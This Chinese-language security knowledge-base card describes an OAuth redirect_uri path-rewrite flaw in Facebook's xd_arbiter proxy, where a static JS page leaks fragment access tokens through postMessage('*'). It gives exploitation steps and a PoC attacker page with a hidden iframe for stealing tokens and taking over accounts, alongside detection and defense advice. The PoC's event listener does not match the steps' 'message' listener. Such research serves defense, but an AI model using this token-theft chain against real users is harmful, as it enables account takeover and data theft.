---
id: web-generic-oauth-redirect-uri-pathinfo-proxy-js-postmessage-token-leak
title: OAuth redirect_uri 把 .php 改成同名目录追加静态 JS：代理页 postMessage('*') 泄露 fragment access_token（Facebook xd_arbiter）
type: scenario
domain: web
path: web/generic/oauth
technique: oauth-redirect-uri-pathinfo-proxy-js-postmessage-token-theft
tags:
- web
- oauth
- postmessage
- token-theft
- redirect-uri
- path-info
- facebook
- sdk
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1213
  verified_at: '2026-12-14T04:43:40+08:00'
  notes: 已对照原文全文与1张图片核对：xd_arbiter.php改为同名目录后追加r目录下静态代理JS，page_proxy读取fragment并parent.postMessage星号泄露token，图01攻击者页面弹窗含origin与access_token；与既有proxy-page卡差异（PATH_INFO文件当目录、静态JS仅回传fragment、真实案例）成立。PoC未执行
url: /docs/web/generic/oauth/web-generic-oauth-redirect-uri-pathinfo-proxy-js-postmessage-token-leak/
draft: false
kb_aliases:
- Facebook OAuth token 泄露
- xd_arbiter 路径改写
- page_proxy postMessage
- redirect_uri 文件当目录
- OAuth fragment token 跨域窃取
---

## 一句话结论

当 OAuth 服务的 `redirect_uri` 校验把某个 `.php` 文件路径当作前缀匹配时，把 `xd_arbiter.php?v=42` 改成 `xd_arbiter/?v=42`（同名目录）即可继续追加 `/r/<hash>.js` 等静态资源路径；该静态 JS 代理页会读取 `location.href` 的 fragment 并 `parent.postMessage(frameName, '*')` 给任意来源的父窗口，攻击者用 iframe 嵌入经 `/connect/ping` 跳转的该 URL 并在父页面监听 message，即可拿到 `#access_token=...`，进而接管第三方应用账户。

## 原理

- **SDK 跨域代理机制**：`Login with Facebook` 的 SDK 通过 `/connect/ping?client_id=...&redirect_uri=https://staticxx.facebook.com/connect/xd_arbiter.php?version=42#origin=...` 发起登录，token 以 fragment（`#access_token=...`）形式随 302 落到 `staticxx.facebook.com` 的 xd_arbiter 代理页；代理页再通过 `postMessage` 把 token 交给父页面（SDK 所在站点）。
- **redirect_uri 校验缺陷（文件当目录）**：校验把 `xd_arbiter.php` 当作可匹配的路径前缀；把 URL 改为 `xd_arbiter/?v=42` 后，服务器把该路径按目录处理（PATH_INFO），于是可以继续追加任意静态资源路径，如 `/connect/xd_arbiter/r/7SWBAvHenEn.js?version=44`，仍处于白名单域且通过校验。
- **代理页泄露点**：被追加的静态 JS（page_proxy）内容为
  ```js
  var frameName = window.location.href.split("#")[1];
  window.parent.postMessage(frameName, "*");
  ```
  它读取 fragment（即 token 及 origin 参数）并以 `targetOrigin='*'` 发送给父窗口——任何来源的父页面都能接收。
- **可被 iframe 嵌入**：该静态资源缺少 `X-Frame-Options`，`window.parent` 的 postMessage 不依赖任何用户交互（不需要 window.open 或点击）。
- **为什么成立**：fragment 不随 HTTP 请求发送、本应只有同源页面可读；但同源的代理 JS 主动把它 postMessage 给任意父窗口，攻击者页面作为父窗口即可跨域收到。根因是 redirect_uri 校验未规范化/未精确匹配 + 代理页 `postMessage('*')` 组合。
- **危害闭环**：窃得的 token 可访问该应用；若拿到第一方 GraphQL 令牌，可查询/添加并确认新电话号码用于账号恢复，且消息、照片、视频等即使隐私设为“仅自己”也可读——直接导致账户接管。

## 触发条件

- OAuth 服务/SDK 把 token 放在 fragment 并依赖同域代理页 postMessage 回传；
- `redirect_uri` 校验按文件路径前缀匹配，且目标服务器对 `file.php/extra/path` 形式按 PATH_INFO/目录处理（或允许在匹配前缀后追加路径）；
- 可到达的同域静态 JS 中存在 `postMessage(location.href 或 fragment, '*')`；
- 代理页未设置 `X-Frame-Options`/CSP `frame-ancestors`；
- 受害者已登录 OAuth 提供方（攻击者诱导其打开攻击页即可）。

## 利用步骤

1. 抓取正常 SDK 登录流程：`/connect/ping?client_id=APP_ID&redirect_uri=https%3A%2F%2Fstaticxx.facebook.com%2Fconnect%2Fxd_arbiter.php%3Fversion%3D42%23origin%3D...`，确认 token 在 fragment。
2. 测试 redirect_uri 改写：`xd_arbiter.php?v=42` → `xd_arbiter/?v=42`（同名目录），确认仍通过校验；在其后追加 `/r/<proxy>.js` 路径。
3. 找到会读取 fragment 并 `parent.postMessage(..., '*')` 的静态代理 JS（本例 `platform/page_proxy/r/7SWBAvHenEn.js`）。
4. 在攻击者页面构造 iframe：`src` 指向 `/connect/ping` 授权 URL（redirect_uri 为第 2 步改写后的地址），父页面注册 `message` 监听收集数据。
5. 诱导受害者访问攻击页；父页面收到形如 `origin=https%3A%2F%2F...&access_token=EAA...` 的字符串，外带到攻击者服务器。
6. 用 token 调用目标 API（`/me`、GraphQL）验证；对第一方 GraphQL 令牌可继续改电话/读消息完成账户接管。
7. 修复观察（原文）：首次修复弃用 `/connect/ping` 并在 XD_Arbiter 中加入 `__d` 中断 JS 执行；但 `__d` 被移到文件底部后 postMessage 又可执行，且 `mbasic.facebook.com/dialog/oauth` 的 302 在所有浏览器可用；最终修复为仅接受绝对 `xd_arbiter.php` 路径、阻止对 xd_arbiter 的重定向、删除该 JS 并加正则过滤。

## PoC

攻击者页面（简化自原文）：

```html
<script>
var app_id = '124024574287414';
var app_domain = 'www.instagram.com';
var exploit_url = 'https://www.facebook.com/connect/ping?client_id=' + app_id +
  '&redirect_uri=https%3A%2F%2Fstaticxx.facebook.com%2Fconnect%2Fxd_arbiter%2Fr%2F7SWBAvHenEn.js%3Fversion%3D44%23origin%3Dhttps%253A%252F%252F' + app_domain;

var i = document.createElement('iframe');
i.setAttribute('style', 'display:none;');
i.setAttribute('src', exploit_url);
document.body.appendChild(i);

window.addEventListener('OAuth', function (FB) {
  alert(FB.data.name);   // 含 origin 与 access_token
}, false);
</script>
```

代理页泄露点：

```javascript
var frameName = window.location.href.split("#")[1];
window.parent.postMessage(frameName, "*");
```

## 变体与关联

- [[web-generic-oauth-token-theft-postmessage-proxy-page]]：同一思路（redirect_uri 操纵到代理页 + `postMessage('*')` 泄露 fragment）的通用场景；本卡差异是 redirect_uri 用“文件当目录追加静态资源路径”（PATH_INFO）而非 `..` 穿越，代理页是静态 JS、只回传 fragment，环境为 Facebook SDK xd_arbiter 白名单域。
- [[web-generic-oauth-token-theft-open-redirect-fragment]]、[[web-generic-oauth-arbitrary-redirect-uri-code-theft]]：redirect_uri 组合开放重定向/任意跳转的对照链。
- 变体：授权码流程下 code 在 query 中，代理页同样会把它 postMessage 出去；PATH_INFO 手法不限于 `.php`，任何把文件路径当目录的服务器配置都适用；同域其它 postMessage 静态脚本可替代。
- 边界：redirect_uri 精确匹配并规范化（禁止路径追加、编码斜杠）、代理页校验 `event.origin` 并指定可信 targetOrigin、设置 `X-Frame-Options: DENY`/`frame-ancestors`、token 绑定受众与 PKCE 时链断。

## 检测与防御

- 检测：`redirect_uri` 出现 `file.php/` 形式的路径追加或指向静态资源；OAuth 回调/代理页被跨源 iframe 嵌入；前端代码 `postMessage(..., '*')` 的消息体含 `location.href`/token；同一 token 被不同 IP 使用。
- 防御：`redirect_uri` 与注册值精确匹配，匹配前规范化并消除路径追加、`..`、编码斜杠；代理页 `postMessage` 必须指定可信 targetOrigin，消息体不得包含 token/location；敏感页设置 `X-Frame-Options: DENY` 或 CSP `frame-ancestors`；隐式流程迁移到授权码 + PKCE；令牌校验受众并做权限检查。
